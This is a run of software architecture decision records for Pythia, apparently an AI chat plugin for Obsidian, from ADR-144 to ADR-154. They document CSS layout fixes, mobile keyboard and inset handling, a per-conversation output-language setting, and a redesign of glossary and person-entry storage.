This ADR fixes one bug and withdraws two claims that three earlier records stated as fact. The bug and the false claims are the same story, which is why they are one record.

**1. Themes never broke the words. Pythia did.**

ADR-131 opened by explaining that Obsidian themes set `word-break: break-all` on table cells, and that this is what rendered `Messbarkeit` as `Messba / rkeit`. ADR-134 repeated it, and ADR-135 built a verification on it — the 2.10.1 screenshot proves "the selector beat the theme".

Measured in headless Chromium with **no theme loaded at all**, only Pythia's own stylesheet, at a width that cannot fit the word:

| cell | line boxes | inherited `word-break` |
|---|---|---|
| inside `.p-ai-body` | **2** — split | `break-word` |
| identical cell outside it | 1 — intact | `normal` |
| inside `.p-ai-body`, inside `.p-scroll-frame` | 1 — intact | `normal` (the ADR-131 fix) |

The culprit is `.p-ai-body { word-break: break-word }`, a Pythia rule, inherited into every cell of every table it renders. `word-break: break-word` is a deprecated alias that behaves like `overflow-wrap: anywhere`: it breaks inside a word *and* collapses the element's min-content width to one character — which is also what let the table shrink so far, the mechanical half of ADR-131's point that was always correct.

**The fix:** `overflow-wrap: break-word` on `.p-ai-body`, `.p-summary-card-md` and the user bubble. It keeps the property's only real job — a long URL must not overflow a 300px panel — while leaving ordinary words intact. Measured against the real stylesheet at 300px: `Messbarkeit` in a plain table cell goes from 2 line boxes to 1, and the long URL still wraps onto 2 lines without overflowing. This fixes mid-word breaking on **every** surface, including the ones `decorateTables` never wraps.

**Why it was believed for three ADRs.** The blame was plausible (themes really do set `break-all`), the harness *emulated a theme* and so could never have distinguished the two causes, and the fix worked — which retired the question before anyone asked whose rule was being overridden. A fix that works is the strongest reason a wrong diagnosis survives. The lesson: **when a fix overrides something, name what it overrides and check that the thing is there.** The check was one measurement without the theme.

ADR-135's finding-3 conclusion survives: the selector does reach the table, and the screenshot does prove it. What it never proved is *whose* declaration it beat — and the answer, an inherited value from an ancestor rather than a theme's competing rule on the same element, means the fix never depended on winning the ADR-065 specificity contest it was credited with winning.

**2. The reference row has no label.**

ADR-140 justified the sources row's 54px label column as "the reference row's existing label width", so Pythia would have one column width instead of two. `.p-ref-row` creates only `.p-pills`; there is no label element and there never has been. `CLAUDE.md` and `docs/design.md` both described a `REFERENZ` label at 54px — the 2026-09-10 locale audit even noted the discrepancy and left it — and ADR-140 read the spec instead of the DOM.

The number stays, for the reason that survives: 54px clears the widest real label (`TEMPLATE`, measured at 49px) with slack for a wider theme monospace. The spec is corrected to describe the row that exists, and ADR-140's third argument against icons — that the words pair this row with `REFERENZ` — is withdrawn. Its first two arguments do not depend on it.

**3. Two smaller fixes shipped with these.**

A glossary anchor credited its definition to `settings.defaultAnthropicModel`, but lookups run on the active provider's *fast* model — so on an OpenAI vault the note claimed an Anthropic model wrote it. The entry now records the model that actually answered (`model=` in the `%% pythia: … %%` marker, `LLMRouter.fastModelFor()`), and entries written before this fall back to the old guess rather than showing nothing. And the two long-standing lint warnings are gone: a stale `eslint-disable` and an unused `App` import.

**Consequence:** words are no longer split mid-word anywhere in Pythia, by Pythia. Three records now say what is true, with the correction visible rather than silently rewritten — a doc that quietly changes its story teaches nothing. +3 tests (769). Build, lint (zero warnings for the first time in this series), file-size and tests green. Not runtime-verified in Obsidian.

---

### ADR-145 — A hairline grid on rendered tables

**Status:** Active

**Context:** ADR-131/134 made a wide table scroll instead of squeezing, and ADR-144 stopped it splitting words. What was left was a readability problem the width fix created rather than solved: at a sidebar's width, one cell wraps to three lines while its neighbour wraps to one, and with no rules between columns the eye loses which line belongs to which column. Borderless tables read well at page width, where rows are one line tall; they stop reading well the moment rows are ragged.

**Decision:** a 1px grid in `--background-modifier-border` on every cell, `border-collapse: collapse` so adjacent cells share one rule rather than stacking two, an outer rule on the table, and `padding: 3px var(--s2)` so the text is not crowded against it. Horizontal padding is the generous half — rows are already tall when cells wrap, so vertical padding stays tight.

**A full grid, not row rules.** Row separators are the conventional quiet choice and are the right one for a page-width table, where the risk is losing your place along a long row. Here the risk is the other axis: a multi-line cell beside a single-line cell is a column-tracking problem, and only vertical rules answer it. The table also scrolls sideways, so a column can be half off-screen — a vertical rule is what tells you that you are looking at a partial column rather than a short value.

**The header gets a heavier bottom rule, not a fill.** `border-bottom-width: 2px` on `th`, same token. A tinted header row would read as a card inside the transcript, which hard rules 3 and 4 exist to prevent, and `--background-modifier-border` at 2px is enough to separate a header from three body rows.

**Alternatives rejected:** *Row rules only* — answers the wrong axis, see above. *A tinted header row* — a background where the design system allows none. *A second, lighter border token for the inner rules* — every colour here has to be an Obsidian variable, and the only quieter one (`--text-faint`) is a text colour, not a divider.

**Verification** (headless Chromium, 300px panel, against an emulated theme forcing `word-break: break-all`, since that is the harness these table ADRs have always used): cells render `1px solid` in the border token, the header's bottom rule is 2px, `border-collapse` is `collapse`, `Messbarkeit` still occupies exactly **one** line box, and the table is 407px inside a 300px frame — still scrollable. The border changes appearance only; every property the earlier table ADRs measured is unchanged.

**Consequence:** a dense table with ragged rows is readable at sidebar width. Costs: a few pixels of width per column from the padding, which the scroll frame absorbs, and one more place that must stay scoped under `.pythia-view` (ADR-065). No behaviour change, no new tests — this is CSS whose only assertion is the harness above. 769 tests still green.


---

### ADR-146 — The composer does not reserve a home indicator

**Status:** Active — reverses ADR-132/134's bottom-inset handling and hard rule 7

**Context:** The dead space below the composer has now been reported four times. ADR-132 blamed a height assignment, ADR-134 corrected that to `env(safe-area-inset-bottom)` and kept the inset behind a measurement, ADR-135 reviewed that measurement and fixed a staleness bug in it. The user has since tested several themes and reports that both the distance and the overflow are Pythia's own.

They are. Measured from the reported screenshot (1188×2576, DPR 3): the accent send button ends at device row 2135, and the panel's background runs to 2261 before the surface below it begins — **126 device px, 42 CSS px, below the send button**, where the design intends `--s2` = 8. The difference is 34px: exactly one iPhone home indicator. So ADR-134's conditional override is not firing on that device — the input area is still taking the full `env()` inset while another leaf sits below it.

**Decision:** stop reserving it. `.p-input-area` is `padding: var(--s2) var(--s3) var(--s1)` — 4px at the bottom, which is also the "reduce it further" the user asked for. `--p-bottom-inset`, `needsBottomSafeArea` and `BOTTOM_EDGE_TOLERANCE` are deleted with it, because they existed only to switch off a padding that no longer exists.

**Why delete the mechanism rather than debug it a third time.** The measurement is sound arithmetic — `containerBottom >= innerHeight - 4` really does describe "the panel reaches the screen edge" — and it has still produced a wrong answer on the only device that matters, twice, for reasons not observable from here. At that point the question is not "what is wrong with the measurement" but **"what is this measurement buying?"** The answer is: a home indicator is only under the composer when Pythia is the bottom-most thing on the screen, and on Obsidian mobile the app's own chrome sits between a sidebar leaf and the screen edge. The inset was insurance against a case that is rare, cheap to fix if it ever appears (one line), and currently costing 34px on every screen.

Two attempts at conditional logic is the signal to ask whether the condition is worth having.

**What stays.** `env(safe-area-inset-bottom)` remains on `.pythia-modal` and the mobile action sheet. Those are full-screen overlays that genuinely touch the screen edge, where the inset does what it claims. The keyboard-overlap half of `keyboardInset.ts` also stays untouched — that one was never in doubt, and it is a different problem: content hidden *behind* a keyboard, not space reserved for nothing.

**Verification:** the harness substitutes 34px for `env(safe-area-inset-bottom)` before measuring, because Chromium reports 0 and would otherwise pass for the wrong reason (the habit ADR-135 established). Result: `padding-bottom: 4px`, 4px between the send button and the input area's bottom edge, and **0px between the input area and the panel's bottom edge** — so the panel now ends where its content ends. 42 → 4.

**Consequence:** ~38px of screen returned on every phone, and one fewer runtime measurement driving a style. The risk, stated plainly: if a Pythia leaf ever *is* the bottom-most thing on a phone, the send button sits 4px above the home indicator instead of clear of it. That is the trade the reporter asked for, having tested it on the device; restoring it is one declaration. **The rule worth keeping: `env()` describes the device, not the element — it cannot tell you whether *this* element is the one at the edge, and any code that tries to bridge that gap is guessing at a fact the layout already knows.** −4 tests (765, with `needsBottomSafeArea`'s suite deleted). Build, lint, file-size and tests green. Not runtime-verified in Obsidian.

---

### ADR-147 — The panel was inset from its own leaf

**Status:** Superseded in mechanism by ADR-167 — the inset was Obsidian's padding on `.view-content`, not on the leaf container; this rule is kept, and ADR-167 adds the one that works. Active — explains, and corrects the reasoning of, ADR-132, ADR-134, ADR-135 and ADR-146. **Its own mechanism was not the one either:** the inset was Obsidian's padding on `.view-content`, not on the leaf container — measured in the app in ADR-165, which keeps this rule and adds the one that works.

**Context:** Five attempts at the dead space below the composer, four of them shipped, none of them fixing it. Each looked at padding *inside* the panel — a height assignment, `env(safe-area-inset-bottom)`, a stale measurement of it, and finally removing it outright.

The user then reported something none of the previous reports contained: **the conversation panel (`der Verlauf`) leaves a small gap on the left and on the right too.**

That single observation falsifies every previous diagnosis at once. `.p-history` is `position: absolute; inset: 0` on `.pythia-view`, so it covers the panel exactly — which makes it an outline of the panel's true edges. And **no padding inside the composer can produce a gap on the left.** The panel was never the wrong size at the bottom; it was inset on three sides, and only the bottom strip was big enough to notice.

**Decision:** neutralize the inset on our own leaf container.

```css
.workspace-leaf-content[data-type="pythia"] { padding: 0; }
.pythia-view { padding: 0; }
```

Scoped by `data-type`, which Obsidian sets from `PYTHIA_VIEW_TYPE`, so no other plugin's leaf is affected.

**Verification** (headless Chromium, against a leaf container carrying `padding: 6px 8px 34px`, the shape the symptom describes): without the rule, the panel and the history overlay are both inset **8px left, 8px right, 34px bottom**; with it, both are flush on all four sides. The harness is checked in the failing direction first, so it cannot pass for the wrong reason.

**What this says about the previous four.** The arithmetic that made `env(safe-area-inset-bottom)` so convincing — 42px measured, 8px intended, difference 34, "exactly one home indicator" — was numerology. 34 is also a perfectly ordinary bottom padding, and the same number arrived by a different route. **A number that matches a hypothesis is not evidence for it when a second mechanism produces the same number**, and that is precisely the trap a measured-looking 34 walked me into.

ADR-146's change is kept: taking the composer's own bottom padding from 8 to 4 was asked for and is still right. Its *explanation* is withdrawn. Together the two changes take the strip from ~42px to ~4px, but they were never the same 34px.

**The method failure is the thing to keep.** Four diagnoses were wrong because every one of them was made from a screenshot that showed only the bottom edge. The decisive fact — that the left and right edges were inset too — was not in any of them, could not be inferred from them, and took one sentence from the person holding the device to supply. **When a fix fails twice, the next move is not a better guess at the same evidence; it is to go and get different evidence.** Asking "does anything else look inset?" would have ended this after the first failure.

**Consequence:** the panel fills its leaf. The bottom strip goes, and so do the side strips nobody had reported. Not runtime-verified in Obsidian, and stated plainly: what is verified is the *mechanism* — a leaf-container inset produces exactly this symptom on exactly these three sides, and this rule removes it. Obsidian's real padding values on the device are not known from here, so if any strip survives this, it is not the leaf container and I will instrument rather than guess again. 765 tests, build, lint and file-size green.

---

### ADR-148 — One language setting, resolved per conversation

**Status:** Active — supersedes the `outputLanguage` setting shipped with ADR-053 (auto / en / de)

**Context:** `outputLanguage` existed, defaulted to `auto`, offered English and German, and reached exactly one half of what Pythia writes: the utility prompts (summary, title, chapter name, glossary definition, favorites synthesis, note summary). The chat answer — the part the user actually reads — was never instructed at all. So a user could set German, watch every summary come back in German, ask a question in English, and get an English answer. The setting looked global and was not.

The request was for a "Sprache" dropdown with six options (Obsidian's language, the conversation's language, German, English, Italian, Spanish), defaulting to the conversation's language — which is what `auto` already did.

**Decision:**

**One setting, both halves.** `outputLanguage` now also feeds `buildSystemPrompt`, so a fixed language governs the chat answer as well as every utility call. This is the substance of the change; adding Italian and Spanish was two lines.

**A global default with a per-conversation override.** The global setting lives in the settings tab; `Conversation.outputLanguage` overrides it and is edited in the conversation settings modal, next to the model, temperature and effort overrides it now sits alongside. `undefined` means inherit — a distinct value, not the global's current value copied in, so a conversation that inherits keeps inheriting when the global setting changes later. Resolution is one method, `BaseProvider.languageLabel(conversation?)`, and every prompt in the class goes through it.

**Two of the six values are resolved rather than named.** `auto` resolves to the empty string, which adds *no instruction at all* — the absence is the feature. Saying "respond in the conversation's language" out loud is weaker than saying nothing, because a model with no language instruction already follows the conversation, whereas one holding a sentence about languages has something to reason about. `obsidian` resolves through Obsidian's UI locale, and follows it into any of the ~30 languages Obsidian ships, not just the four offered explicitly: a French Obsidian gets French. An unrecognizable locale falls back to English, not to `auto` — the user asked for a fixed language and silence would not give them one.

**Two instruction shapes, not one.** Utility prompts keep the one-line `langInstruction` ("Respond in Italian."). The system prompt gets `langDirective`, which is longer on purpose: a utility call produces one line from one instruction, whereas a chat answer has to hold its language across many turns against a user typing in another one. Naming that conflict — "even when the user writes to you in another language" — is what stops the model drifting back to the language of the question.

**What the setting does NOT touch.** The prompt optimizer. It rewrites the user's own prompt, and rewriting a German prompt into Italian would destroy the thing it was asked to improve. The optimizer works in the language it is given; that is correct and deliberate.

**Alternatives rejected.** *Per-conversation only* — the setting is a standing preference for most users, and making them set it per conversation is the wrong default even if the override is the more precise control. *Global only* — a bilingual vault has conversations in both languages, and one global switch makes the user choose which half to get wrong. *Clamping `obsidian` to the four listed languages* — it would hand a French user English answers while the dropdown says it follows Obsidian.

**Threading.** Four utility methods (`defineTerm`, `generateChapterName`, `generateConversationTitle`, `summarizeNotes`) had no conversation in reach; each gained an optional trailing `conversation?` parameter, mirrored on `LLMProvider` and `LLMRouter`, and every call site that has one now passes it. A glossary lookup still runs on the default provider's fast model — only the language rides along, not the provider choice.

**Consequence:** the setting now means what its name says. `langInstruction`/`langSuffix` changed signature — they take the *resolved label*, not the setting code, so there is one place that knows how a setting becomes a language. +16 tests (781 across 52 files), with the language suite split into `tests/outputLanguage.test.ts` because `messageUtils.test.ts` hit its 600-line budget. Build, lint, file-size and tests green. Not runtime-verified in Obsidian.

---

### ADR-149 — The glossary note is the interchange format

**Status:** Active — extends ADR-136/137; narrows `aliases` and moves it out of the provenance comment

**Context:** The question that started this was "are there standards for glossaries?", and the reason behind it was the opposite of a feature request: the user wants terms captured in Pythia and *drilled somewhere else* — browsed flashcard-style to learn the definitions met while reading. Not built here.

That reframes what the glossary note is for. Pythia's unique contribution is capture: it is inside the conversation, it holds the passage, it can ask the model. Browsing, testing and scheduling are solved problems with mature tools, and rebuilding them inside a 300px sidebar is the expensive mistake. **The note is therefore not a private store; it is the integration surface.**

Three findings followed.

**Only half of this has standards.** Terminology *content* is well standardized — SKOS (W3C) for the concept/label model, ISO 12620 for data-category names, ISO 704 for what makes a definition a definition, TBX (ISO 30042) for termbase interchange. Flashcard *drilling* has no standard at all; there is only de-facto tooling. So "use a standard" buys a clean, portable data model and does not buy a review app — those are separate decisions, and only the first one is ours.

**A field in a comment does not exist.** `aliases` lived inside `%% pythia: … %%`. That is an Obsidian comment, invisible to every external reader — so the moment the note has to be read by another tool, every field stored there is simply missing. This was invisible while Pythia was the only reader.

**The flat alias list could not name a language.** "Zählern" (an inflection) and "counter" (a translation) sat in one list with nothing to tell them apart. Tolerable while the vault was effectively bilingual; wrong as of ADR-148, which shipped six output languages — an Italian answer could file `contatore` against a German entry with no record of which language it belonged to.

**Decision:**

**Split the note by audience, not by tidiness.** Everything a reader needs — definition, `Forms:`, `Translations:`, `Context:` — is visible markdown. Only provenance (`source`, `updatedAt`, `model`) stays in the comment, because it is machine state rather than content. The `## Term` heading already provides the question/answer boundary, so no specific tool has to be chosen now: adapting to one later is a mechanical transform, not a re-modelling.

**`aliases` becomes same-language only; `translations` is language-tagged.** This is SKOS's distinction — an `altLabel` is same-language, and a label in another language differs by its language tag, not by being a different concept. Both are registered in the term index, so an Italian answer still marks "contatore" and opens the entry filed under "Zähler".

**`context` is new: one verbatim sentence from the passage.** ISO 12620 calls this an attested *context*. `defineTerm` is deliberately prompted for "the sense that applies here", which makes every definition depend on a passage the entry did not keep — so an entry read anywhere but next to its originating answer was quietly decontextualized. One sentence fixes that and costs one field.

**ISO 704's rules go into the prompt.** Name the broader category and what distinguishes the term within it; be substitutable for the term in a sentence; never define a term with itself; never open with "is when". Away from its passage, a circular or "is when" definition says nothing — and away from its passage is now the normal case.

**Labels are English in every vault.** `Forms:`, `Translations:`, `Context:` are keys, not prose: an external reader has to find them without per-vault configuration, which a localized label cannot offer. Stated as a deliberate cost, not an oversight.

**Alternatives rejected.** *TBX or SKOS/RDF as the storage format* — both destroy every property ADR-136 chose a markdown note for: a user cannot hand-correct XML, the file stops reading correctly with no plugin installed, and `[[Glossary#Term]]` stops resolving. TBX also serves CAT tools, which is not this use case. *Committing to one flashcard tool's syntax now* — the tool is undecided, and the fields are the part that would have to be right either way. *Building a reviewer and a scheduler* — explicitly not wanted, and the reason the standards question was asked.

**Compatibility.** The parser reads both shapes: legacy `aliases=` in the comment still loads, so a glossary written by an earlier build keeps marking its variants. Entries are upgraded lazily when re-defined; nothing is rewritten wholesale, per ADR-136's rule that the file is hand-edited between writes. Three characters are stripped from visible values — the `·` and `|` separators, and `%`, because a stray `%%` in the body would open a comment and swallow the rest of the note.

**What was deliberately not touched.** The inline glossary anchor still shows the definition alone. Context is redundant there (the passage is on screen), and the anchor is a lookup surface, not a study surface.

**Consequence:** the glossary note can be read by something other than Pythia, which is the whole point. +16 tests (797 across 52 files). Build, lint, file-size and tests green. Not runtime-verified in Obsidian — and the note format change in particular deserves a look at a real glossary before trusting it.

---

### ADR-150 — One note per term; the glossary folder is the database

**Status:** Active — supersedes ADR-136's storage choice and most of ADR-149's note format. Storage and themes only; person entities follow in ADR-151

**Context:** The requirement that broke the old storage was "browse the definitions I met, grouped by theme, and let authors enrich them". Verified against the documentation rather than assumed:

- Obsidian **Bases** is a core plugin, and **"each row is a file, and each column is a property of that file"**. Views: table, list, cards, kanban, map.
- **Dataview** inline fields (`Key:: Value`, bold keys supported, formatting stripped at index time) attach to the **page**. There is no per-heading scope; list items are indexed individually, headings are not.

So a single glossary note with `## Term` headings can never produce a per-term row, in either tool. **A theme-filtered deck is a per-term view**, which makes one note per term not a preference but the precondition for the feature. ADR-149's careful visible-label format was solving the wrong half: it made fields visible to a reader, but left every term invisible as a *row*.

**Decision:**

**One note per term**, in `<root>/Terms/`, with the data as frontmatter properties and the definition as the body. Theme notes live in `<root>/Themes/`.

**Properties, not our own labels.** `aliases` is Obsidian's **native** property, so search, autocomplete and linking work with no code of ours. Translations are flat keys (`term_en`, `term_it`) because Obsidian properties have no object type and a flat key becomes a Base column, which a list of `"en: counter"` strings cannot; the set is finite — the six languages of ADR-148. `theme` holds `[[links]]`, so the theme note gets backlinks for free.

**Contexts became plural.** One note per term means a term met in three conversations is one entry with three attestations. They are blockquotes in the body rather than a property: prose, unbounded in number, and useless as a Base column.

**The theme note is the deck, not a pointer to one.** It carries an embedded base filtered to itself (`theme.contains(this.file.link)`), so opening it *is* browsing that deck — a Cards view. Written once and never rewritten: the user owns it afterwards.

**`Conversation.theme === undefined` means "follow the conversation name"** — not a copy of the name. The distinction is the whole feature: a conversation that is following gets its theme renamed when the LLM titles it after the first exchange, while a pinned theme does not. `effectiveTheme()` resolves it in one place; the settings field writes `undefined` for an empty input, never the name.

**A fork inherits a resolved theme.** Copying `theme` verbatim would hand a fork `undefined`, and the fork would then follow its *own* name — inheriting nothing. So the fork is pinned to the source's effective theme, which is also what makes "inherited, but changeable" true.

**Renaming is centralized.** `ConversationService.renameConversation` is now the only path that changes a conversation's name, because the old name is needed *before* the assignment and four call sites were each doing it themselves. The theme note is moved with `fileManager.renameFile`, which is the call that rewrites the `[[links]]` in every term note — `vault.rename` would not.

**Merge, never overwrite.** A re-lookup adds themes and contexts to the existing note and keeps a `manual` definition as written; only the anchor's explicit regenerate replaces it. This is what makes a term met in several conversations one note, and what makes multi-author enrichment mostly conflict-free — two people editing different terms edit different files.

**What this deletes.** `renderEntry` and `upsertGlossaryEntry` are gone: we no longer write that format, and a writer for a format nothing writes is how two formats quietly drift apart. `parseGlossary` survives as the migration's reader, and its tests were rewritten against a **literal** 2.13.x fixture rather than a re-implemented renderer — a fixture generated by our own code could drift with it and still pass. Reading is now Obsidian's job: `all()` takes frontmatter from `metadataCache` and reads **no file at all**; the body is read for the one term whose anchor is opened (`hydrate`).

**Migration is a button, not a startup step.** Non-destructive, idempotent, and it leaves the old note untouched — the only way a user learns it worked is by looking, so it has to be safe to run twice.

**Alternatives rejected.** *List item per term in one note* — Dataview indexes list items, but Bases does not (row = file), so it would forfeit the core-plugin route and give up `## Term` headings, which are why `[[Glossary#Term]]` links worked. *Note per theme containing its terms* — reintroduces exactly the constraint being fixed, and a term can only be in one deck. *Keeping ADR-149's labels* — they make fields visible to a human reader and a term invisible to every query surface.

**Costs, stated plainly.** This reverses ADR-136's single-note decision and makes ADR-149's label format legacy one day after shipping it — the aliases/translations split, the context field and the ISO 704 prompt rules from that ADR survive; the storage does not. Homonyms are now worse than they were: two senses of one spelling need two note titles, and no disambiguation convention is implemented yet. Vault clutter is real, confined to one folder. `settings.ts` paid the ADR-097 ratchet with a `ui/glossarySettings.ts` extraction.

**Consequence:** a theme-filtered deck is a saved filter the user makes in a core plugin, and Pythia builds no browse UI, no scheduler and no export. +34 tests (823 across 53 files). Build, lint, file-size and tests green. **Not runtime-verified in Obsidian** — and this one writes into the vault, so the migration deserves a look at a real glossary before it is trusted.

---

### ADR-151 — People are glossary entries

**Status:** Active — extends ADR-150. The person-lookup resolution policy was chosen by the user with the risk stated; see "The decision that was not mine"

**Context:** The request was "a user highlights a name, and in future conversations that person is highlighted with info about them and the notes stored in Obsidian." Read plainly, that is ADR-136 with a different noun. Mark every occurrence, open an anchor, resolve vault-first — none of that is about terminology; it is about **entities**, and terms were simply the first kind.

**Decision: one mechanism, two kinds.** `GlossaryEntry.kind` is `"term" | "person"` (undefined reads as term, so every existing entry keeps its meaning). People are notes in `<root>/People/` with `type: person`, which is what a Base filters on. Everything else is shared: the folder format, the merge rule, the theme property, the anchor, and — importantly — **one term index**. People and terms are matched in a single alternation, because two passes over every text node of every message is precisely the cost that index exists to avoid.

**What differs, and only this.** Where an entry is filed; how it is resolved; and how the mark is drawn. A person mark is a **solid** faint underline where a term is dotted — the mark is the only signal of what a tap will open, so it has to differ; solid goes to the person because a name is the rarer of the two on a page and can afford the heavier stroke. The anchor is literally `.p-term-anchor` plus a modifier that changes the left rule to `double`, continuing the series (solid fork, dashed merge, dotted term, double person). Not a second set of rules — ADR-142 recorded what happens when a near-twin gets its own copy.

**The prompt is where a person genuinely differs.** `defineTerm` asks the model to explain a term as used in the passage. `describePerson` asks it to say what the *passage establishes* and to add outside knowledge only if confident it is the same person — and, explicitly, to say it does not know rather than guess. A term the model has never met is rare; a person it has never met is the normal case in a working vault, where the names are colleagues, clients and counterparties. A model that leads with recall writes a plausible biography for a stranger.

**The decision that was not mine.** I recommended vault-only for people, with no model tier: a named private individual is personal data, and a confidently invented biography is indistinguishable from a recorded one to whoever reads the note next. The user chose vault-first-then-model-knowledge with that risk stated, and that is their call. What I built in as a consequence: the model tier is the fallback rather than the source, the prompt is instructed to decline rather than guess, and every generated entry carries `source: model` **visibly** in the note — so the distinction between recorded and generated survives into the artifact, which is where someone will eventually act on it.

**Alternatives rejected.** *A separate PersonService with its own index and marks* — two implementations of mark-anchor-resolve, drifting from the first day, for a difference that is three fields wide. *Storing people on the conversation* — the same reason ADR-136 refused it for terms: a person met once should be known everywhere afterwards, including in conversations that do not exist yet. *A `person` subtype of the term prompt* — the instruction that matters ("say you do not know") is specific to people, and burying it in a shared prompt would make it easy to lose.

**What this deletes.** The duplicated selection rule. Define and Person accept the same shape of selection — a short span in assistant content, the whole message as its passage — and that was written twice within an hour of people existing. It is now `ui/entitySelection.ts`, pure enough to unit-test, which paid the ADR-097 budget `SelectionController` had just broken.

**Consequence:** a name highlighted once is marked in every conversation, its note carries theme links like any term, and a Base filtered `type == "person"` is a people directory the user builds themselves. +16 tests (839 across 54 files). Build, lint, file-size and tests green. **Not runtime-verified in Obsidian**, and the person prompt's refusal behaviour in particular is the thing to check first on a real name the model cannot know.

---

### ADR-152 — Two regressions in the conversation panel's search row

**Status:** Active — corrects ADR-107's auto-focus on mobile and restores the clear control ADR-108's reset removed

**Context:** Two reports about the same row.

**1. The clear (✕) is gone.** I could not find one in this panel's history, so it was most likely never ours: WebKit draws a clear button on a search field for free, and `.pythia-view input { -webkit-appearance: none }` — ADR-108's reset, which stops Obsidian's form-field fill from greying our inline inputs — removes it. Either way the fix is the same, and it is not a workaround: a native clear button is WebKit-only and effectively unstyleable, so unpicking a reset that exists for a good reason to get one back would be the worse trade. **The control belongs to us.**

**2. Auto-focus makes the bottom of the list unreachable on iOS.** ADR-107 opens the panel with the search input focused. On a phone that raises the on-screen keyboard immediately, and the keyboard **overlays** the webview rather than resizing it — so the panel keeps its full height and its last rows sit underneath. The last conversations cannot be tapped.

The panel already had a fix for this (`d3b3665`, "keep the last conversations reachable above the keyboard"), and the fix was a **hand-rolled copy** of arithmetic that already existed, tested, in `ui/keyboardInset.ts`. The copy lost the part that mattered: `MIN_KEYBOARD_INSET`. Without that floor, Obsidian's own bottom chrome measures as an obstruction, so the list was padded *at rest* as well — which does not help reach the last rows and costs a strip of the list on every open.

**Decision:**

**Add an explicit clear button**, hidden until the field has content so the row is a plain loupe + field at rest. `mousedown` is prevented so the button does not steal focus from the input — on a phone that would dismiss the keyboard the user is still typing on — and the clear happens on click. Re-focus only if the input already had focus: tapping ✕ with the keyboard up should keep it up, and must not raise one that was down.

**Do not auto-focus on mobile.** Auto-focus is a *keyboard* affordance: you open the switcher and type. On a touch device it covers the bottom of the very list the panel exists to show, to solve a problem — reaching the keyboard — that the user has not got. The panel now opens showing conversations, and the keyboard arrives when the user taps the field. Desktop is unchanged.

**Use the shared `keyboardOverlap` / `watchViewport`** instead of the local copy. The duplicated arithmetic is deleted.

**Why the inset fix is kept as well as the focus fix.** The keyboard can still be open — the user tapped the field and is searching — and the last rows must be reachable then too. The focus change removes the *unbidden* keyboard; the inset handles the wanted one. Fixing only one of them leaves a real case broken.

**Verification:** the mobile test was checked in the failing direction first — with `Platform.isMobile` honoured it passes, with the guard removed it fails — so it cannot pass because `activeElement` happened to be something else. The clear-control tests assert the hidden→visible transition and that clearing restores the full browse list, not just an empty field.

**Consequence:** a phone user opening the panel sees conversations rather than half a list and a keyboard, and a search can be cleared without selecting and deleting text. One copy of the keyboard arithmetic instead of two. +3 tests (842 across 54 files). Build, lint, file-size and tests green. **Not runtime-verified on iOS** — which is where both reports came from, so both deserve a look on the device.

---

### ADR-153 — Run-in labels in the sources row; no wikilink brackets

**Status:** Active — supersedes ADR-140's label column and its bracketed vault references

**Context:** A screenshot of a research answer with nineteen web citations. The `WEB` row wraps to five lines, and **only the first one starts at the label column** — every wrapped line begins at the container edge. The column ADR-140 introduced is doing nothing on four lines out of five while charging 54px for all of them.

The cause is not a tuning problem, and it was always going to happen: `.p-sources-row` is `display: flex; flex-wrap: wrap`, and **a wrapped flex line starts at the container edge, not under the first item.** There is no hanging indent in flex wrapping. The 54px could therefore only ever align each row's first line — which looked correct in every two-or-three-citation case it was designed against, and fell apart the first time a row wrapped.

ADR-144 already corrected one false claim about this column (that 54px was borrowed from the reference row, which has no label at all). The remaining claim — that the column makes stacked rows start at one x — is false too, for rows long enough to matter.

**Decision:**

**A run-in `Label:` instead of a column.** `Web: alleninstitute.org ↗ …`. The label joins the flow ahead of the first entry, so there is no alignment to fail to hold, and 54px of a ~300px sidebar comes back on every line. Title case with a colon rather than the old spaced uppercase: a colon is what makes a run-in read as a prefix rather than a heading, and the colon is added in code so a translator cannot drop it.

**No `[[ ]]` brackets on vault and template references.** ADR-140 drew them because `[[…]]` is what "a note you can open" looks like in Obsidian. That was sound when the row had nothing else to say what a name was — but the run-in label now says it out loud, so the brackets repeat a fact already stated and spend four characters doing it on the row that just ran out of width. The affordance survives where it already lived: accent colour plus a hover underline, the same as every other openable reference in the panel.

**The row's one remaining distinction is the `↗`.** A web entry is `example.com ↗`; a note is a bare accent-coloured name. That is enough, because the label has already declared which kind of row this is.

**What is unchanged.** The row order (template → vault → web, from the reader outwards), one label per row type unconditionally (ADR-144), the template carrying no citation number, and the numbers on everything that has one.

**Not changed elsewhere: the context inspector keeps its brackets.** Its note list has no label at all, so there the brackets are the only thing marking a name as a note. The two surfaces look different now, and that is the point — one of them says "Vault:" and the other does not.

**Alternatives rejected.** *A hanging indent* — `display: flex` cannot produce one; it would mean rebuilding the row as text flow with `text-indent`, to align something the label already identifies. *Icons instead of words* — ADR-140 rejected this and was right: at 11px a template and a note have no distinct glyph, and the reporter says the same. *Keeping the column and shrinking it* — the column's problem is that it does not apply to wrapped lines, which no width fixes.

**Consequence:** a nineteen-citation row reads as prose and fits the sidebar. +4 tests (846 across 54 files). Build, lint, file-size and tests green. **Not runtime-verified in Obsidian** — the report was a screenshot from a phone, and that is where the fix should be looked at.

---

### ADR-154 — The on-accent label is pure black or white, and says so twice

**Status:** Active — narrows ADR-130's accent-contrast pick; `readableOnAccent` itself is unchanged

**Context:** The Send button rendered a dark label on the accent fill — the primary action of the plugin, hard to read, on a phone.

The machinery for this already existed and was correctly wired: `applyAccentContrast` publishes `--p-on-accent` on `.pythia-view`, from `buildUI` and again on every `css-change`, and all four accent-filled surfaces consume it. So the question was not "why is there no mechanism" but **"why does a working mechanism produce a dark label"** — and there turned out to be two candidate answers, neither of which can be ruled out from here, and both of which are worth closing.

**The value it publishes.** `readableOnAccent` was offered the theme's `--text-on-accent` and `--text-on-accent-inverted` as candidates and kept the better one *whenever it cleared AA*, to respect a theme that deliberately tints its on-accent label. But black and white are the two highest-contrast choices that exist against any colour — **no theme token can beat both** — so deferring to a token can only ever lower contrast, and a token sitting just over 4.5 is still hard work at 10px mono. Respecting a theme's taste is not worth an unreadable primary action.

**The property that actually paints.** These buttons are `all: unset`. `all` resolves every property, including `-webkit-text-fill-color`, and that property is *inherited* — so `unset` makes it `inherit`, and the label inherits the surrounding `--text-normal`. **WebKit reads `-webkit-text-fill-color` in preference to `color`**, so on WebKit the `color:` line never gets a say, no matter what `--p-on-accent` holds. This is the mechanism that best explains a dark label under a correct value, and it is invisible on any engine that does not implement the property.

**Decision:** fix both.

